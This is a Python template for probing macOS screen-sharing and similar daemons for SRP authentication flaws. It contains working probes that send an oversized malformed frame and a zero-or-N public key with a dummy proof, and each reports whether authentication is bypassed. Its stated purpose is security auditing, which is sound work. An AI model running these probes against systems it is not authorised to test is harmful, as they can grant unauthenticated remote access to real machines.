#!/usr/bin/env python3
"""
Reusable template for SRP/PAKE pre-auth state-machine audits.

This is a starting point, not a turnkey exploit. Fork it for each target daemon
(`screensharingd`, `AppleVNCServer`, ARD, VPN daemons, wireless pairing, etc.)
and fill in the protocol-specific handshake layout derived from the current
build's binary.

Checks to implement per target:
1. Frame/message-length error propagation — every length-validation branch must
   return a protocol error, not a stale success from a previous read.
2. SRP public value A checked modulo N (reject A mod N == 0, RFC 5054 §2.5.4).
3. Salt s, server public value B, and client proof M1 length-checked.
4. Security-type / negotiation state does not transition to post-auth before
   credential verification finishes.
5. Session crypto installed only after a verified handshake.

Usage after filling in the protocol-specific TODOs:
    cp scripts/templates/srp-pake-state-machine-probe.py scripts/<daemon>-auth-probe.py
    python3 scripts/<daemon>-auth-probe.py TARGET_IP [PORT]

Exit codes:
    0 - probe completed, see JSON output
    1 - network / protocol error
    2 - argument error
"""

import sys
import socket
import struct
import json

DEFAULT_PORT = 5900
TIMEOUT_SEC = 15

# TODO: set from the target daemon's disassembly / network trace.
PROTOCOL_VERSION = b"RFB 003.889\n"
SEC_TYPE_VALUE = 36  # SRP for screensharingd; change per target


def recv_exact(sock, n):
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError(f"recv_exact: wanted {n}, got {len(buf)}")
        buf += chunk
    return buf


def protocol_greeting(sock):
    """
    TODO: implement target-specific greeting / version / security-type negotiation.
    Must return the list of offered auth/security types, or raise ConnectionError.
    """
    server_ver = recv_exact(sock, 12)
    if not server_ver.startswith(b"RFB "):
        raise ConnectionError(f"unexpected banner: {server_ver!r}")
    sock.sendall(PROTOCOL_VERSION)
    n = recv_exact(sock, 1)[0]
    if n == 0:
        elen = struct.unpack(">I", recv_exact(sock, 4))[0]
        raise ConnectionError(recv_exact(sock, elen).decode(errors="replace"))
    return list(recv_exact(sock, n))


def build_client_hello(user: bytes = b"root"):
    """
    TODO: implement target-specific client hello / step-1 message.
    For screensharingd SRP this is three big-endian length fields + username.
    """
    n = len(user)
    step1 = bytearray(n + 15)
    struct.pack_into(">III", step1, 0, n + 11, n + 7, n)
    step1[12:12 + n] = user
    return bytes(step1)


def parse_server_challenge(challenge: bytes):
    """
    TODO: implement target-specific challenge parsing.
    Return a dict with at least: N, g, salt, B, and any options/flags.
    Raise ValueError if the layout does not match expectations.
    """
    # Example layout for screensharingd security type 36 (macOS 26.6/25G72):
    # [4] inner length, [1] flags, [2] N len, [N] N, [1] gap, [1] g len, [g] g,
    # [1] salt len, [salt] salt, [2] B len, [B] B, [..] options
    if len(challenge) < 7 + 512 + 6:
        raise ValueError(f"challenge too short: {len(challenge)}")
    off = 4  # skip inner length
    off += 1  # flags/version
    n_len = struct.unpack(">H", challenge[off:off + 2])[0]
    off += 2
    if off + n_len > len(challenge):
        raise ValueError(f"N length {n_len} exceeds challenge")
    N = challenge[off:off + n_len]
    off += n_len
    if len(challenge) - off < 6:
        raise ValueError("challenge truncated after N")
    gap = challenge[off]
    g_len = challenge[off + 1]
    g = challenge[off + 2] if g_len == 1 else None
    salt_len = challenge[off + 3]
    salt = challenge[off + 4:off + 4 + salt_len]
    if len(salt) != salt_len:
        raise ValueError("salt truncated")
    b_len_off = off + 4 + salt_len
    if len(challenge) < b_len_off + 2:
        raise ValueError("challenge truncated before B length")
    b_len = struct.unpack(">H", challenge[b_len_off:b_len_off + 2])[0]
    B = challenge[b_len_off + 2:b_len_off + 2 + b_len]
    if len(B) != b_len:
        raise ValueError("B truncated")
    options = challenge[b_len_off + 2 + b_len:]
    return {"N": N, "g": g, "salt": salt, "B": B, "options": options,
            "_gap": gap}


def send_step1_expect_challenge(sock, user: bytes = b"root"):
    """
    TODO: adapt to the target's step-1 response shape.
    Returns (challenge_bytes, next_field_to_read) where next_field_to_read is
    whatever the server sends immediately after the challenge (e.g. SecurityResult
    is not sent until the client provides A/M1).
    """
    types = protocol_greeting(sock)
    if SEC_TYPE_VALUE not in types:
        raise ConnectionError(f"security type {SEC_TYPE_VALUE} not offered (got {types})")
    sock.sendall(bytes([SEC_TYPE_VALUE]) + build_client_hello(user))
    challenge_len = struct.unpack(">I", recv_exact(sock, 4))[0]
    challenge = recv_exact(sock, challenge_len)
    return challenge


def probe_frame_length_error_propagation(sock):
    """
    TODO: build a malformed frame whose length field triggers a validation branch.
    A vulnerable daemon returns success / enters post-auth state.
    A fixed daemon returns an error or disconnects.
    """
    types = protocol_greeting(sock)
    if SEC_TYPE_VALUE not in types:
        return {"test": "frame_length", "status": "skipped",
                "reason": f"security type {SEC_TYPE_VALUE} not offered"}

    # Example: screensharingd oversized SRP frame.
    big_len = 24488
    buf = bytearray(big_len)
    declared = big_len - 2
    if declared < 0x8000:
        declared |= 0x00040000
    struct.pack_into(">I", buf, 0, declared)
    sock.sendall(bytes([SEC_TYPE_VALUE]) + build_client_hello() + bytes(buf))

    try:
        result = struct.unpack(">I", recv_exact(sock, 4))[0]
        if result == 0:
            return {"test": "frame_length", "status": "bypass_present",
                    "note": "server returned success after malformed oversized frame"}
        return {"test": "frame_length", "status": "appears_fixed",
                "note": "server rejected malformed oversized frame"}
    except (ConnectionError, socket.timeout):
        return {"test": "frame_length", "status": "appears_fixed",
                "note": "server disconnected on malformed oversized frame (expected)"}


def probe_zero_key_mod_n(sock):
    """
    Test whether the server rejects A mod N == 0.
    RFC 5054 §2.5.4 requires rejecting A mod N == 0.
    """
    try:
        challenge = send_step1_expect_challenge(sock)
        params = parse_server_challenge(challenge)
    except (ConnectionError, ValueError) as e:
        return {"test": "zero_key", "status": "indeterminate",
                "note": f"could not obtain/parse challenge: {e}"}

    N = params["N"]
    a_zero = b"\x00" * len(N)
    a_n = N

    # First: literal A == 0 should be rejected.
    sock.sendall(struct.pack(">I", len(a_zero)) + a_zero)
    try:
        zero_result = struct.unpack(">I", recv_exact(sock, 4))[0]
    except (ConnectionError, socket.timeout):
        return {"test": "zero_key", "status": "indeterminate",
                "note": "server disconnected after A=0"}

    # Second: fresh connection with A = N.
    peer = sock.getpeername()
    sock2 = socket.create_connection((peer[0], peer[1]), timeout=TIMEOUT_SEC)
    try:
        send_step1_expect_challenge(sock2)
        sock2.sendall(struct.pack(">I", len(a_n)) + a_n)
        # Server may now wait for M1. Send a dummy proof and observe result.
        dummy_m1 = b"\x00" * 64
        sock2.sendall(struct.pack(">I", len(dummy_m1)) + dummy_m1)
        sock2.settimeout(20)
        try:
            n_result = struct.unpack(">I", recv_exact(sock2, 4))[0]
            if n_result == 0:
                return {"test": "zero_key", "status": "bypass_present",
                        "note": "A=N accepted and authentication succeeded",
                        "A_zero_rejected": zero_result != 0,
                        "A_N_rejected": False}
            return {"test": "zero_key", "status": "check_present",
                    "note": "A=N rejected (mod-N zero check enforced)",
                    "A_zero_rejected": zero_result != 0,
                    "A_N_rejected": True}
        except socket.timeout:
            return {"test": "zero_key", "status": "check_missing",
                    "note": "A=N accepted past literal check, no result after dummy M1",
                    "A_zero_rejected": zero_result != 0,
                    "A_N_rejected": False}
    except Exception as e:
        return {"test": "zero_key", "status": "indeterminate",
                "note": f"error during A=N test: {e}"}
    finally:
        sock2.close()


def probe_length_checks(sock):
    """
    TODO: implement short/long salt, B, and M1 length tests for the target.
    A fixed server rejects all of them; a vulnerable server may accept one and
    enter post-auth state or crash with a non-zero FAR.
    """
    return {"test": "length_checks", "status": "todo",
            "note": "fill in target-specific salt/B/M1 length mutations"}


def probe_security_type_transition(sock):
    """
    TODO: verify no security type installs session crypto / post-auth handlers
    before credential verification finishes.
    """
    return {"test": "security_type_transition", "status": "todo",
            "note": "fill in target-specific security-type state-machine test"}


def run_probe(target, port):
    results = {"target": target, "port": port, "tests": []}

    for test_fn in (probe_frame_length_error_propagation,
                    probe_zero_key_mod_n,
                    probe_length_checks,
                    probe_security_type_transition):
        try:
            sock = socket.create_connection((target, port), timeout=TIMEOUT_SEC)
            try:
                results["tests"].append(test_fn(sock))
            finally:
                sock.close()
        except Exception as e:
            results["tests"].append({"test": test_fn.__name__, "status": "error",
                                     "error": str(e)})

    return results


def main():
    if not sys.argv[1:]:
        print(__doc__)
        sys.exit(2)
    target = sys.argv[1]
    port = int(sys.argv[2]) if len(sys.argv) > 2 else DEFAULT_PORT
    print(json.dumps(run_probe(target, port), indent=2))


if __name__ == "__main__":
    main()
